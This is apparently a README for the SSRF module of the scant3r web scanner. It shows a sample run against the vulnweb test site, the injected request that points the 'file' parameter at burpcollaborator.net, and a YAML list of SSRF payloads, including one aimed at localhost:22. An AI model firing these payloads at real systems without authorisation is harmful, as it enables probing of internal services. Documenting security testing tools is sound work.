this module made for scan the target from ssrf


simple command
```bash
$  echo 'http://testphp.vulnweb.com/showimage.php?file=test' | ./scant3r.py -m ssrf 


   ____              __  ____
  / __/______ ____  / /_|_  /____
 _\ \/ __/ _ `/ _ \/ __//_ </ __/
/___/\__/\_,_/_//_/\__/____/_/

[!] Coded by: Khaled Nassar @knassar702
[!] Version: 0.8#Beta

[INFO][2021-08-07,21:51:08] scant3r -> Load ssrf Module
[INFO][2021-08-07,21:51:08] scant3r -> Run modules.python.ssrf
[INFO][2021-08-07,21:51:09] show_msg -> 
[+] SSRF: http://testphp.vulnweb.com/showimage.php
  Method: GET
  payload: http://burpcollaborator.net/
  match: Burp Collaborator Server
  regex: False
        ---- Request ----
        
GET http://testphp.vulnweb.com/showimage.php?file=http%3A%2F%2Fburpcollaborator.net%2F HTTP/1.1
User-agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:86.0) Gecko/20100101 Firefox/86.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: text/html

        
        --------
```
        
wordlist: `modules/python/ssrf/payloads.yaml`

```yaml
# PAYLOAD:
#    - text: "FIND THIS TEXT"
#    - regex: true # User REGEX OR NOT
'http://burpcollaborator.net/': 
    - text: 'Burp Collaborator Server'
    - regex: false

'http://localhost:22':
    - text: 'php_network_getaddresses: getaddrinfo failed: Temporary failure in name resolution'
    - regex: false

```